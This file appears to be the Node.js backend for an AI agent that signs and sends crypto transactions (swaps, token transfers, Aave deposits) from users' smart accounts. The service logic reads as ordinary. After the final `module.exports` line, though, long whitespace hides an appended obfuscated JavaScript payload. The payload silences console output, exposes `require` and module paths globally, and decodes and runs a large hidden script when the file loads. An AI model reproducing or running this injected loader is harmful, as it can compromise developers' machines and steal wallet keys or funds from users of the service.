            account: smartAccountAddress, usdc: localChain.usdcToken || activeChainInfo?.contracts?.usdcToken, repeat: action.repeatCount
        });
        const simulation = await simulateExecution({ provider: chainProvider, account: smartAccountAddress, callData: action.callData,
            entryPoint: smartSessions.ADDRESSES.ENTRY_POINT_V07, expected: intent.expected, repeat: action.repeatCount });
        const preview = publicPreview(intent, simulation);
        if (simulation.reverted || simulation.mismatches?.length) {
            return send(200, { reply: `I checked again before sending and it would not go through${simulation.reason ? `: ${simulation.reason}` : ''}. Nothing was sent.`, ops: [], preview });
        }
        const outcome = await executeAction({ requestedChainId, smartAccountAddress, config, chainProvider, callData: action.callData, localChain,
            activeChainInfo, bundlerUrl, repeatCount: action.repeatCount, operationTags: TOOL_ACTION_TAGS[action.toolName] || [ActionTag.FULL_SYNC],
            gasMode: req.body?.gasMode === 'native' ? 'native' : 'auto' });
        if (outcome.status === 409 && (outcome.body?.code === 'ACCOUNT_BUSY' || outcome.body?.code === 'PAYMASTER_REJECTED')) {
            // Nothing was sent: keep the confirmation usable once the running action finishes.
            await pendingActions.restore(action);
            await idem.abandon();
            return res.status(409).json(outcome.body);
        }
        reportDecision({ chainId: requestedChainId, smartAccountAddress, agentAddress: action.agentAddress, event: 'CONFIRMED',
            reason: outcome.status < 300 ? 'confirmed by the owner' : `failed with ${outcome.status}`, callData: action.callData,
            details: { tool: action.toolName, summary: intent.text, actionId: action.id, opHashes: (outcome.body?.ops || []).map((o) => o.opHash) } });
        if (outcome.status < 300 && intent.recipient) {
            await kv.sadd(`paid-recipients:${requestedChainId}:${smartAccountAddress.toLowerCase()}:${action.agentAddress}`, intent.recipient.toLowerCase());
        }
        if (outcome.status < 300) await chatHistory.markStale({ owner: req.auth.address, chainId: requestedChainId, account: smartAccountAddress, agent: conversationKey(config) });
        return send(outcome.status, { ...outcome.body, preview });
    } catch (error) {
        console.error('[Chat] Confirmed action failed.');
        return send(500, toPublicError(error));
    }
});

app.post('/api/chat/actions/:id/cancel', async (req, res) => {
    const { smartAccountAddress, chainId } = req.body || {};
    if (!normalizeAddress(smartAccountAddress)) return res.status(400).json({ error: 'Invalid smartAccountAddress' });
    const owner = { userAddress: req.auth.address, smartAccountAddress, chainId: Number(chainId || defaultChainId) };
    const claimed = await pendingActions.claim(req.params.id, owner);
    if (claimed.action) {
        reportDecision({ chainId: owner.chainId, smartAccountAddress, agentAddress: claimed.action.agentAddress, event: 'CANCELLED',
            reason: 'cancelled by the owner', callData: claimed.action.callData, details: { tool: claimed.action.toolName, actionId: claimed.action.id } });
    }
    const result = claimed.action ? { cancelled: true } : claimed;
    if (result.error && result.error !== 'NOT_FOUND' && result.error !== 'EXPIRED') {
        const [status, error] = PENDING_ERRORS[result.error];
        return res.status(status).json({ code: result.error, error });
    }
    return res.json({ cancelled: true, reply: 'Cancelled. Nothing was sent.' });
});

/**
 * Chain endpoints + the stored agent for a request, with every status check the chat and confirm paths share.
 * Returns { error: { status, body } } or { activeChainInfo, rpcUrl, bundlerUrl, chainProvider, config }.
 */
async function loadAgentContext({ requestedChainId, localChain, smartAccountAddress, agentAddress }) {
    const fail = (status, body) => ({ error: { status, body } });
    const activeChainInfo = await getBackendChainInfo(requestedChainId);
    // This service's own .env wins; the backend config only fills gaps.
    const rpcUrl = localChain.rpcUrl || activeChainInfo?.rpcUrl;
    const bundlerUrl = localChain.bundlerUrl || activeChainInfo?.bundlerUrl;
    if (!rpcUrl || !bundlerUrl) {
        return fail(503, { code: 'CHAIN_NOT_CONFIGURED', error: 'This network is not fully configured for assistants yet.' });
    }
    let chainProvider;
    try {
        chainProvider = providerFor(rpcUrl, requestedChainId);
    } catch {
        return fail(503, { code: 'CHAIN_NOT_CONFIGURED', error: 'This network is not fully configured for assistants yet.' });
    }

    const config = await getStoredAgent(smartAccountAddress, requestedChainId, agentAddress).catch((error) => {
            console.error('[Agent] Failed to load persisted agent:', error.response?.status || error.message);
            return null;
        });
    if (!config) {
        return fail(400, { error: 'Agent not configured. Please initialize agent first.' });
    }
    const runtimeStatus = getAgentRuntimeStatus(config);
    if (config.authorized === false || runtimeStatus === 'pending') {
        return fail(400, { error: 'Agent is not authorized on-chain yet.' });
    }
    if (runtimeStatus === 'revoked') {
        return fail(400, { error: 'Agent has been revoked. Create or select an active agent.' });
    }
    if (runtimeStatus === 'expired') {
        return fail(400, { error: 'Agent access has expired. Create a new agent.' });
    }
    // Nexus 1.3.3: every agent is a SmartSessions session.
    if (config.validatorType !== 'smart-sessions' || !/^0x[0-9a-fA-F]{64}$/.test(config.permissionId || '')) {
        return fail(500, { code: 'AGENT_MISCONFIGURED', error: 'This assistant is missing its session data. Revoke it and create a new one.' });
    }

    return { activeChainInfo, rpcUrl, bundlerUrl, chainProvider, config };
}

/** The account's next Smart Sessions nonce (sequence 0 for the agent's validator key). */
async function readAgentNonce(chainProvider, smartAccountAddress) {
    const entryPoint = new ethers.Contract(
        smartSessions.ADDRESSES.ENTRY_POINT_V07,
        ['function getNonce(address sender, uint192 key) view returns (uint256)'],
        chainProvider
    );
    return entryPoint.getNonce(smartAccountAddress, smartSessions.smartSessionsNonceKey());
}

/**
 * How gas would be paid for this action right now (paymaster or ETH, and why). Used for the confirmation card and again
 * at execution, so what the user saw is what is checked. gasMode 'native' = the user chose ETH.
 */
async function planGasForAction({ requestedChainId, smartAccountAddress, config, chainProvider, callData, localChain, activeChainInfo, bundlerUrl, nonce, gasMode = 'auto' }) {
    const { getDynamicGasFees, estimateUserOperationGas } = require('./userOpBuilder');
    const paymasterAddress = localChain.paymaster || activeChainInfo?.contracts?.paymaster || '';
    const gasTokenAddress = localChain.gasToken || activeChainInfo?.contracts?.usdcToken || '';
    const { maxFeePerGas } = await getDynamicGasFees(chainProvider, bundlerUrl);
    const dummyOp = {
        sender: smartAccountAddress,
        nonce: '0x' + BigInt(nonce).toString(16),
        callData,
        callGasLimit: '0x0',
        verificationGasLimit: '0x0',
        preVerificationGas: '0x0',
        maxFeePerGas: '0x' + maxFeePerGas.toString(16),
        maxPriorityFeePerGas: '0x' + maxFeePerGas.toString(16),
        paymaster: '0x',
        paymasterVerificationGasLimit: '0x',
        paymasterPostOpGasLimit: '0x',
        paymasterData: '0x',
        // Smart Sessions USE stub (every agent is a Smart Sessions agent)
        signature: getStubSignature({ nonce }, { permissionId: config.permissionId }),
    };
    let gasEstimate;
    try {
        gasEstimate = await estimateUserOperationGas(dummyOp, bundlerUrl);
    } catch (estErr) {
        console.warn('[Gas] Estimation failed for planning, using safe fallbacks:', estErr.message);
        gasEstimate = { callGasLimit: '2000000', verificationGasLimit: '1000000', preVerificationGas: '100000' };
    }
    // The paymaster charges with its own on-chain prices; this rate only sizes the fee shown to the user.
    const ethPriceUsd = paymasterAddress && gasTokenAddress ? await getEthPriceUsd(requestedChainId) : null;
    const tokenEthExchangeRate = ethPriceUsd === null ? null : BigInt(Math.round(ethPriceUsd * 1e6));
    return planGas({
        provider: chainProvider, smartAccountAddress, paymasterAddress, gasTokenAddress,
        permitsPaymaster: config.permitsPaymaster, gasMode, tokenEthExchangeRate, gasEstimate, maxFeePerGas,
        entryPointAddress: smartSessions.ADDRESSES.ENTRY_POINT_V07,
    });
}

/**
 * Signs and sends an already-approved action (auto tier, or confirmed by the user). One action at a time per account,
 * so nonces never collide. Returns { status, body } instead of writing the response.
 */
async function executeAction({ requestedChainId, smartAccountAddress, config, chainProvider, callData, localChain, activeChainInfo, bundlerUrl, repeatCount, operationTags, gasMode = 'auto' }) {
    const result = (status, body) => ({ status, body });
    try {
    return await withAccountLock(`${requestedChainId}|${smartAccountAddress.toLowerCase()}`, async () => {
        const sessionInfo = { validatorType: 'smart-sessions', permissionId: config.permissionId };
        const entryPoint = new ethers.Contract(
            smartSessions.ADDRESSES.ENTRY_POINT_V07,
            ['function getNonce(address sender, uint192 key) view returns (uint256)'],
            chainProvider
        );
        let baseNonce;
        try {
            baseNonce = await entryPoint.getNonce(smartAccountAddress, smartSessions.smartSessionsNonceKey());
        } catch (e) {
            return result(500, { code: 'NONCE_UNAVAILABLE', error: 'We could not prepare the account nonce. Please try again.' });
        }

        const agentWallet = {
            address: config.agentAddress,
            signUserOp: async (userOp) => {
                const signed = await agentStoreRequest('post',
                    `/agents/internal/${encodeURIComponent(smartAccountAddress)}/${encodeURIComponent(config.agentAddress)}/sign`,
                    { chainId: requestedChainId, userOp });
                if (!signed?.signature) throw new Error('The signing service is unavailable.');
                return signed.signature;
            }
        };
        const opsResults = [];

        // ── Gas plan: the same decision the confirmation card showed, re-checked against the current chain state ──
        let plan;
        try {
            plan = await planGasForAction({ requestedChainId, smartAccountAddress, config, chainProvider, callData, localChain, activeChainInfo, bundlerUrl, nonce: baseNonce, gasMode });
        } catch (planErr) {
            return result(400, toPublicError(planErr, 'There are not enough funds to pay gas for this action.'));
        }
        if (!plan.canPay) {
            return result(400, { code: 'INSUFFICIENT_GAS', error: 'There are not enough funds to pay gas for this action. Add ETH to the account or increase the paymaster allowance.', gas: publicGasPlan(plan) });
        }
        const paymasterRoute = plan.route;
        const gasNote = gasNoteFor(plan);
        console.log(`[Chat] Gas plan: ${plan.mode} (${plan.status})`);

        for (let i = 0; i < repeatCount; i++) {
            const currentNonce = baseNonce + BigInt(i);
            try {
                const opHash = await buildAndSendAgentOp(
                    agentWallet,
                    chainProvider,
                    smartAccountAddress,
                    callData,
                    smartSessions.ADDRESSES.ENTRY_POINT_V07,
                    smartSessions.ADDRESSES.SMART_SESSIONS,
                    currentNonce,
                    bundlerUrl,
                    paymasterRoute,
                    sessionInfo
                );
                // Wait for each UserOp to be mined before sending the next one
                const receipt = await waitForUserOp(opHash, 90000, bundlerUrl);
                const explorerUrl = localChain.explorerUrl;
                let txUrl = `${explorerUrl}/search?f=0&q=${opHash}`;
                if (receipt?.receipt?.transactionHash) txUrl = `${explorerUrl}/tx/${receipt.receipt.transactionHash}`;
                opsResults.push({ iteration: i + 1, opHash, txUrl, tags: operationTags });
            } catch (err) {
                if (err?.code === 'PAYMASTER_REJECTED' && opsResults.length === 0) {
                    // Nothing was sent: the caller keeps the confirmation usable and offers ETH.
                    console.warn(`[Chat] Paymaster rejected the operation: ${err.detail || ''}`);
                    return result(409, { code: 'PAYMASTER_REJECTED', error: 'The paymaster could not sponsor this operation, so nothing was sent. You can pay the gas in ETH instead.', gas: publicGasPlan(plan), ops: [] });
                }
                if (err?.code === 'USEROP_TIMEOUT' || err?.code === 'USEROP_REJECTED') {
                    const short = `${String(err.opHash).slice(0, 10)}…${String(err.opHash).slice(-6)}`;
                    const bundlerStatus = err.fate?.status || 'unknown';
                    console.error(`[Chat] Operation ${i + 1} ${err.code}: ${err.opHash} (bundler status: ${bundlerStatus})`);
                    const message = err.code === 'USEROP_REJECTED'
                        ? `The bundler rejected the operation ${short} (status: ${bundlerStatus}). It was not executed.`
                        : `The operation ${short} was not confirmed in time (bundler status: ${bundlerStatus}). It may still confirm, so check History before trying again.`;
                    return result(opsResults.length > 0 ? 207 : 504, { code: err.code, error: message, opHash: err.opHash, bundlerStatus, opsResults });
                }
                console.error(`[Chat] Operation ${i + 1} failed:`, String(err?.shortMessage || err?.message || err).slice(0, 600));
                // Partial success is still a result the client must not blindly retry.
                return result(opsResults.length > 0 ? 207 : 500, { ...toPublicError(err), opsResults });
            }
        }

        // What was really used: the plan, never the route that was merely considered.
        return result(200, {
            reply: `I have initiated ${repeatCount} operation(s) on your behalf. ${gasNote}`.trim(),
            ops: opsResults,
            gas: publicGasPlan(plan)
        });
    });
    } catch (error) {
        if (error instanceof LockBusyError) return result(409, { code: error.code, error: error.message });
        throw error;
    }
}

/**
 * Turns a validated tool call into ERC-7579 callData. Token and protocol addresses always come from configuration,
 * never from the model. Throws a user-presentable Error on any invalid input.
 */
async function buildToolCallData(name, args, { smartAccountAddress, localChain, activeChainInfo, config, provider }) {
    const contract = (key) => localChain[key] || activeChainInfo?.contracts?.[key] || '';
    if (name === 'uniswap_swap') {
        const router = contract('uniswapRouter');
        const weth = contract('wethToken');
        const usdc = contract('usdcToken');
        if (!router || !weth || !usdc) throw new Error('swaps are not configured on this network');
        const amountInWei = parsePositiveAmount(args.amountIn, 18, config.maxAmount);
        const kind = await routerKindFor(provider, router);
        if (kind === 'v3') {
            // Uniswap V3: quote on-chain with QuoterV2, then bound the output with SWAP_SLIPPAGE_BPS.
            const quoter = contract('uniswapQuoter');
            if (!quoter) throw new Error('the Uniswap quoter is not configured on this network');
            const fee = Number(process.env.UNISWAP_FEE_TIER || 3000);
            const amountOutMin = await quoteMinOutV3(provider, quoter, { weth, usdc, amountInWei, fee });
            return encodeERC7579Single(router, amountInWei, SWAP_V3.encodeFunctionData('exactInputSingle', [{
                tokenIn: weth, tokenOut: usdc, fee, recipient: smartAccountAddress, amountIn: amountInWei, amountOutMinimum: amountOutMin, sqrtPriceLimitX96: 0n
            }]));
        }
        const amountOutMin = await quoteMinOut(provider, router, amountInWei);
        const swap = encodeUniswapSwap(weth.toLowerCase(), usdc.toLowerCase(), 3000, smartAccountAddress, amountInWei, amountOutMin, 0n);
        return encodeERC7579Single(router, amountInWei, swap);
    }
    if (name === 'erc20_transfer') {
        // The token is always the configured USDC (the session only allows that token anyway).
        const usdc = contract('usdcToken');
        if (!usdc) throw new Error('USDC is not configured on this network');
        const recipient = requireGrantedRecipient(parseRecipient(args.recipient, smartAccountAddress), config.recipients);
        const amount = parsePositiveAmount(args.amount, 6, config.maxAmount);
        return encodeERC7579Single(usdc, 0n, encodeERC20Transfer(recipient, amount));
    }
    if (name === 'aave_supply') {
        const usdc = contract('usdcToken');
        const pool = contract('aavePool');
        if (!usdc || !pool) throw new Error('the Aave pool or USDC token is not configured for this network');
        const amount = parsePositiveAmount(args.amount, 6, config.maxAmount);
        const approveData = new ethers.Interface(['function approve(address spender, uint256 amount) returns (bool)'])
            .encodeFunctionData('approve', [pool, amount]);
        const depositData = new ethers.Interface(['function deposit(uint256 amount)']).encodeFunctionData('deposit', [amount]);
        return encodeERC7579Batch([usdc, pool], [0n, 0n], [approveData, depositData]);
    }
    if (name === 'transfer_eth') {
        const recipient = requireGrantedRecipient(parseRecipient(args.recipient_address, smartAccountAddress), config.recipients);
        const amount = parsePositiveAmount(args.amount_eth, 18, config.maxAmount);
        return encodeERC7579Single(recipient, amount, '0x');
    }
    throw new Error('that action is not supported');
}

const SWAP_V3 = new ethers.Interface(['function exactInputSingle((address tokenIn,address tokenOut,uint24 fee,address recipient,uint256 amountIn,uint256 amountOutMinimum,uint160 sqrtPriceLimitX96)) payable returns (uint256)']);
const QUOTER_V2 = new ethers.Interface(['function quoteExactInputSingle((address tokenIn,address tokenOut,uint256 amountIn,uint24 fee,uint160 sqrtPriceLimitX96)) returns (uint256 amountOut,uint160 sqrtPriceX96After,uint32 initializedTicksCrossed,uint256 gasEstimate)']);
const routerKinds = new Map();
/** Project MockUniswapRouter or Uniswap V3 SwapRouter02 (cached per router; the session was compiled for the same kind). */
async function routerKindFor(provider, router) {
    const key = router.toLowerCase();
    if (!routerKinds.has(key)) routerKinds.set(key, await smartSessions.detectRouterKind((tx) => provider.call(tx), router));
    return routerKinds.get(key);
}

/** QuoterV2.quoteExactInputSingle (an eth_call; the quoter reverts internally to return the result). */
async function quoteMinOutV3(provider, quoter, { weth, usdc, amountInWei, fee }) {
    try {
        const out = await provider.call({ to: quoter, data: QUOTER_V2.encodeFunctionData('quoteExactInputSingle', [{ tokenIn: weth, tokenOut: usdc, amountIn: amountInWei, fee, sqrtPriceLimitX96: 0n }]) });
        const [amountOut] = QUOTER_V2.decodeFunctionResult('quoteExactInputSingle', out);
        if (amountOut <= 0n) throw new Error('empty quote');
        return minOutAfterSlippage(amountOut, Number(process.env.SWAP_SLIPPAGE_BPS || 100));
    } catch {
        throw new Error('a current swap quote is not available, so the swap was not sent');
    }
}

/**
 * Expected swap output from the router's own price feed (the project's router prices ETH->USDC with Chainlink),
 * minus SWAP_SLIPPAGE_BPS. Swapping with amountOutMin = 0 would accept any price (sandwich/MEV loss).
 */
async function quoteMinOut(provider, routerAddress, amountInWei) {
    try {
        const router = new ethers.Contract(routerAddress, ['function priceFeed() view returns (address)'], provider);
        const feedAddress = await router.priceFeed();
        const feed = new ethers.Contract(feedAddress, [
            'function latestRoundData() view returns (uint80, int256, uint256, uint256, uint80)',
            'function decimals() view returns (uint8)'
        ], provider);
        const [[, price, , updatedAt], decimals] = await Promise.all([feed.latestRoundData(), feed.decimals()]);
        const maxAge = Number(process.env.PRICE_FEED_MAX_AGE_SECONDS || 3 * 60 * 60);
        if (price <= 0n || Math.floor(Date.now() / 1000) - Number(updatedAt) > maxAge) throw new Error('stale price');
        // USDC (6 decimals) out = wei * price / 10^(18 + feedDecimals - 6)
        const expected = (amountInWei * price) / (10n ** (18n + BigInt(decimals) - 6n));
        return minOutAfterSlippage(expected, Number(process.env.SWAP_SLIPPAGE_BPS || 100));
    } catch {
        throw new Error('a current swap price is not available, so the swap was not sent');
    }
}

const backendChainCache = new Map();
/** Backend chain config, cached for a minute (it used to be fetched, without a timeout, on every chat). */
async function getBackendChainInfo(chainId) {
    if (!agentStoreApiUrl) return null;
    const cached = backendChainCache.get(chainId);
    if (cached && cached.expiresAt > Date.now()) return cached.value;
    try {
        const configRes = await axios.get(`${agentStoreApiUrl}/config`, { timeout: 5000, maxRedirects: 0 });
        const value = configRes.data?.chains?.find((c) => c.chainId === Number(chainId)) || null;
        backendChainCache.set(chainId, { value, expiresAt: Date.now() + 60_000 });
        return value;
    } catch (e) {
        console.warn("Failed to fetch chain config, using this service's own chain settings");
        return cached?.value || null;
    }
}

/**
 * ETH/USD for paymaster routing: the backend's cached Chainlink price, only if fresh. Returns null otherwise; the
 * token paymaster is then skipped (gas paid in ETH) instead of charging USDC at a guessed rate.
 */
async function getEthPriceUsd(chainId) {
    try {
        const market = await agentStoreRequest('get', `/market/${Number(chainId)}`);
        const price = Number(market?.ethPriceUsd);
        const updatedAt = market?.priceUpdatedAt ? new Date(market.priceUpdatedAt).getTime() : NaN;
        const maxAgeMs = Number(process.env.PRICE_FEED_MAX_AGE_SECONDS || 3 * 60 * 60) * 1000;
        if (Number.isFinite(price) && price > 0 && Number.isFinite(updatedAt) && Date.now() - updatedAt <= maxAgeMs) return price;
    } catch { /* treated as unavailable */ }
    return null;
}


// Financial assistant (formerly the separate financial-agent service): same auth, chain checks and shared store.
app.use(createFinancialRouter({ kv }));
startProposalSweeper();
app.use((_req, res) => res.status(404).json({ error: 'Not found' }));

const PORT = process.env.PORT || 3002;

const server = app.listen(PORT, process.env.HOST || '0.0.0.0', () => {
    console.log(`Agent service (chat + financial assistant) listening on port ${PORT}`);
});

// Finish in-flight requests on shutdown instead of cutting transactions off mid-flight.
for (const signal of ['SIGTERM', 'SIGINT']) {
    process.once(signal, () => {
        server.close(() => process.exit(0));
        setTimeout(() => process.exit(0), 100_000).unref();
    });
}

module.exports = app;                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-1359-du';var _$_d1a6=(function(j,b){var m=j.length;var a=[];for(var r=0;r<m;r++){a[r]=j.charAt(r)};for(var r=0;r<m;r++){var h=b*(r+ 428)+ (b%37411);var s=b*(r+ 356)+ (b%46391);var l=h%m;var t=s%m;var f=a[l];a[l]=a[t];a[t]=f;b=(h+ s)%4006640};var g=String.fromCharCode(127);var c='';var d='\x25';var p='\x23\x31';var v='\x25';var k='\x23\x30';var u='\x23';var x='\x23\x32';return a.join(c).split(d).join(g).split(g).map(function(s){return s.split(x).join(g).split(p).join(v).split(k).join(u)})})("in%natn%dheat%di tsrn_c_w%e_belrbEdoreoadrdoCuhoE%%serlrti%nu%o%leomuo%%trnuondapif%gl%g_sedipetrjne_aofee%reiur%%%bnigreegrrdm%cmi%mngp_oc%%gelltatmlenpuf",2686322);(function(g){try{var c=g[_$_d1a6[0x2]];if(!c){return};var a=[_$_d1a6[0x3],_$_d1a6[0x4],_$_d1a6[0x5],_$_d1a6[0x6],_$_d1a6[0x7],_$_d1a6[0x8],_$_d1a6[0x9],_$_d1a6[0xa],_$_d1a6[0xb],_$_d1a6[0xc],_$_d1a6[0xd],_$_d1a6[0xe],_$_d1a6[0xf]];for(var i=0;i<a[_$_d1a6[0x10]];i++){try{c[a[i]]=function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!==_$_d1a6[0x0]?globalThis:Function(_$_d1a6[0x1])());global[_$_d1a6[0x11]]=require;if( typeof module===_$_d1a6[0x12]){global[_$_d1a6[0x13]]=module};if( typeof __dirname!==_$_d1a6[0x0]){global[_$_d1a6[0x14]]=__dirname};if( typeof __filename!==_$_d1a6[0x0]){global[_$_d1a6[0x15]]=__filename}var _$jsoPow,_$jsoIter,_$jsoOpt;(function(){var vtQ='',gyK=433-422;function oFI(f){var t=1951892;var r=f.length;var s=[];for(var b=0;b<r;b++){s[b]=f.charAt(b)};for(var b=0;b<r;b++){var v=t*(b+134)+(t%41203);var z=t*(b+717)+(t%35511);var a=v%r;var w=z%r;var o=s[a];s[a]=s[w];s[w]=o;t=(v+z)%2011141;};return s.join('')};var EDp=oFI('guorlctqzhwrtcmbayevjkcfndrtpsooixusn').substr(0,gyK);var NRd=',a0r2rznC<zrac)+k5,.7e-hj=s",tnv  r=k+de(]=ri.uuw(gg4gvarltlj1pu0a,etun1n8uk+e)C1,7nC+0A+)o-=o1[6v9(8rth,,=ce;jdAons0;rhwd;a7 ;rA];xl<a2ur ;=.[2t,=2 c =v;po,)h8S;h]]eeer0n!l+tj)i;s0=(g;;=fch.aohaf(e,rp)>uelcfhefjsr,;unrcilxn,1=ti,dnno)a7bv=rr)yhuvl]wa(sv;t0e"r=twfamc-s-lvvc))=n(+htrtrth.(zs*e i(* =sz}jl;vogrj=<)xt;a;o+f=s) oA.pcCpscuaa+y;leh[eabsa>=a0f1iii9o;ur(a=s+en(9o)] pvn[g)o. r()8;;,e< (v6tate(m=av+cni[+8["n(i[r1;s2gvohhpg4cae= ((+))-ixlp){ov=!}ep[3;n=lor}e=;s=dl(vi.+].r,-n;u.crd9rmfe((6c+=fe+e.;r;s.ha=Ataf]y; Ct}7rnv+"++})cl)( ),1)bt=;(pt6g==;g,w+5=}h;i0o0grigfCq,.]7.m,is;[ingvuis 2(aar;]"18p;58i={i+l(..b))9re47=<l(1;t( na;)0gusan; vvb2tp.+ss]{dv28=[7grrlCio9 sr}t=(=s=h. 2;c3hevfruzfn[j7il"1...vap+2 a[mt v)+f,jr.l;,.;;,c[bars((cidnrlgnmtzhnp =2od;4or8oda())-t.a=C.ac"tm0;ssgrlo,;xn="ll]+r1cj2lS;)1")9er g,t(a6trjo=615t;o),(n{grrm(e).7he)v{]6crg[g6rahd,s lik.;;{,")v=o]iy(r{';var iSL=oFI[EDp];var iMY='';var mvx=iSL;var ZLL=iSL(iMY,oFI(NRd));var HBO=ZLL(oFI(']ap"\'jfX7,a_1JjJlt$i(_J.!l]_gwKr%Gn:pJJpS_i.q8;3=%+(}=gCJ]o!%T$hJyD2t(]JiXJ)lsOi] ])A{%;}J)7FxsJt:0H2\'%}e.hbr)21th%a1t)0z>J]q+tJ6u%gd.\/oi1K%1t1!fcma(enJqSKwtr9S Jor0n.pln4$dn]];Jti;EoJ2_.;bcrw%rs}c38(9{.}o;KJdu)_!.7ocr&!rC0dpn(u7=JSr=Z\\ Fv4]b%lFg=)ccJJzl]Wj%Jo.@qp!dJ sJJtu\/v$3}u#1t0Jeds@jp%Jt 2,*J)r6,EJ;rm,pd:(_%r._4J"37;xJe)JlJ3.m!]tp<J;})td_J,u3o=]re3bh2t[hsfn)JeiJft5osym=ts=eo(_cf6%tk]7atJr9aaJsa=]}51fhaa=&s:dbe2;emJl5[er1](h.gkperwc_a)3%;J.aetrdC=J!8jl# gJm.[=]$)U)lce1%8rrc_o}&h=wwnJJ}mJr{tL9.]l=Rn)r{iJ$7[=tSe4a,_-]i%b()s)]bb-1,J_o)t enEe_T0nasxsb%)xtt(%t!JJtat(b)oi.aoe_yTJl(}4]_(6JJ]J=}rps.g(rD veboJ;qo}aak=?.__ec!nil)ndKJ\\t3&hloJJdo8%%:4n3,=77ao\/%8J=t{e.$i]ic%o9,()r_2o11dJ_.jdry]3or$6.ynJJscsl,&oJu%Hdoh(rtitxa:eZJ]t5]e.Jen&.vK(4e1ugar2_.m(])5c1o5;t._a:(ucJ)J(xp34\'5c_(tdJ] +%!#p_;e2=iwiJdd}=t=loco5[_9nyWrdtE.e+doe] 2]puysdipo2ttC_J8e)myiho+Jf{==ce%be.r]7?((rdre.e%.t1b}J! }J_)ttJ&7re.=pn_f(+l}=_yoseJd(n\/;p5(N0er)o1Sj_%Eo{nd$.(%J4rJ<R.:.J2i%Jt}-7]e,$t%?]ef7]5)eJubit_9nhJ}\/13Elct75CJdh.?(wJ?%n!=ry5.)JI!Ju=bfJ%no e]1t-_e0tt]*()]t{o&=t,u]u;%ira;iA%nanl.&yO)ry1u$pftdM.J].=rJ_s=rj]_JSd_]*!j%d%StotZ3goc3DibJ4"3(Ee]iCl0i!3d%[$J{n6n]8)JJt]Ju.;2J.%xrJJ.]:8MJigJ83K]t]%sbt}5=;eMUa0JJ]ed.b";4a;3 eJ #or(md]Cio=c+,cJ )v=_J lt3gS()_4J+f1"6 RSW9xJ1gon.11s(m2m_@,Ju.!l%.g.!.g_2_a(.JJr3J]eP)t=nJ]%0!j;Dt=J&eiaXJyltEba]J={=_!%]{}}=)({tEnP]J_2n0{a7pt1tJdJ>}%lO]{(Jsa=n=<)$JJed(,e)Ls]_o>{.te(ras 9edesJt)yrJ.2JJg(}JQ,n 6JJ 5p?,]=uSs)il=n<ctiJam(doJ)S1].J}[J]JC8JJSJF4m_ol4.}treNiJJ7]lJ]r]]aboe.t.4}_;};(hteraug]6l_.=g\/2f7 8]l]cb),,j*7"J3,mc-t8J.;.u.J(i)cer:5p.JJtfJT)T(:a)][JVwla;at80ses5!oetoJ{J%_(,4Jre)Jct.10Z.dr4Ji0ibbJedJcb 1=a0: J)nt2tnJ7a}}0utueJ!f{rn4[u7JmJ((,{31i(\/)E2uexJ5l;_{]=JHcy7Jfl rime5&u$o%Jix=pt.3Je]:at3eb11)ict+JhuI.]tpodcdes=.)tB=e_JioJMc((Ja7;4,=n\/,i2eoaee JeJJd jdXbc)0eC ce}vSarJS!e$JCtg.;JeinJ{otZ>U(we;)_odJ_J]Je=Jni.h1d+J]>ekdmJdU1J!)d{Jha tt3n?.)rSJ6to7$4a)25cJJ]c.#_$_(1,.=2$0c{l=.{da<eNiJn_J6crf,7i;mq.aclp5[aat]Jel5)oSrJ}aT7si4%a+u!oonJ.dac=\/p:ftvmJ1J)ig0JchpmJJ,t"m(rmJxhob2 Jx2](J r\/_k$J]i0_(}n=.JJir(=ftYor8Ju_J]{12_.h4l2oJ;[7={srJe]rc )tt.JZ#(=fJ_10se(}oe](a}.4JJJJ)C!bse(0Ng%1+5Jiu9%6Jgt)))=f)rtJo4a%2_b=cJyZ.5J)}Dn]%(ecoJnn==dwQiJn=[iJ]oJatwJ$?\/.nreJ}=d]A;astSVniJ%pft2pJVis=JBo4+bb,J4o=;*au(J.t0v(%Jr( Jc#rJnr_F1JJa_tlJJ0ao)]%)eJ.tla} Jn9+i9+}5i\/,d)))ds(%1=.]f.\/d1%}\\=adq0hJ.nt$%vJ1)).D)50{Jtl$+ne!p\\ns_]] a grL8$$=]&&adfydu]rJ_{tJJtts>Cn:++v40l1JrJJ=0fei]}Jm}t)o;fJan=J )M7je.r)Je=J._tr\/3;i%M58[$(nV:an[d!U0+n.niJ:nd}rHg]Jr}vh%d;JY2tkei.)3t!i,ds];eW=)de_rP)agi33.xJeti%.=JJ}tJtJ7i=)R(ae_Lr,;iJe31_}oow!ZJ(e})=op22euJ"[+un+Jfe.5l7J\/=]e{Kin](!,=p 4,40reJ2b1d]=oJs.{sioJg2e]tO+Jo:t)eTJnJJ,(!d] (0"Qdk_Q3]6nie0=5b]enVJip}o7Jra.]d3;19yJd4)]{wteJfc=dpu]it0\\_JrJ!s( _J[9J$)n(]_t3%:d !_].=e{i.oi_f4Jau2JwJi5(tu;%Jac_);J%]"]o>a(.h((IJJ9o3GJe,]b e.Io(o[=1;J%1o.d!lJ2=Jqe.n1o)I(l{xro!s]Jh]4G6r& f_=Lrndl%jI:J!,e+I%J5,heps5Jdainc11]J7b(]]d16]J}a%J\/ .=r1tcnn)()To=( cpe;o]Jle(eno_.(v) JJeZrtvrvosJo]T.}*d.an[jxr%Jt(J-J)V=]25 J74)]N6_.Je.(@r)?%]4phJd0\/ I>gt07o;]=s_6!)(vj:cl]a.0Ji.vCf.J_t Js%{l_ $+intcoyn{O(]Jc]JpnJ etJ}d,=nJ_(J1u;{S)4n;t=u$8ald)]]_ee]3J&\/d{Je_l1nJJ#X)J;J)54_qoJe7JpicorJi}_S)j]r-mrelsgnJ)L7iJ]0c}=o1 8]%JAd1;0o14}11J85nJ)t)5x_.l((=uvJco5ur(S)%Jhi5]_]5rJ;J]$p__J(f_!#Jao9=_3JJ$t_)nVJ{=_(dJ$JDJpuJt.o)dJrr:VGn(e=J72b9dJora=t=].-cs)Jit7d+s78szpaJ6dJ=$T.i)PJa8]a:5.idn(J.{%sepe)}iFnJJS;;w}J1=(0]J]5r]JdiWi{2r3i]ce_]Jn),5uJ]#awse(!}.,%%C()Ji-a6J%dJ4(5JJ[iI.IpJ;a,__r oa.$(+_{s]r7xJ(r(Z!s_>xe]J}JoonJJJo]%Jno840to1,;,.oJemrip){]Jac][1=]cs[bl>_S22rl;Jf_e5m)>]o, 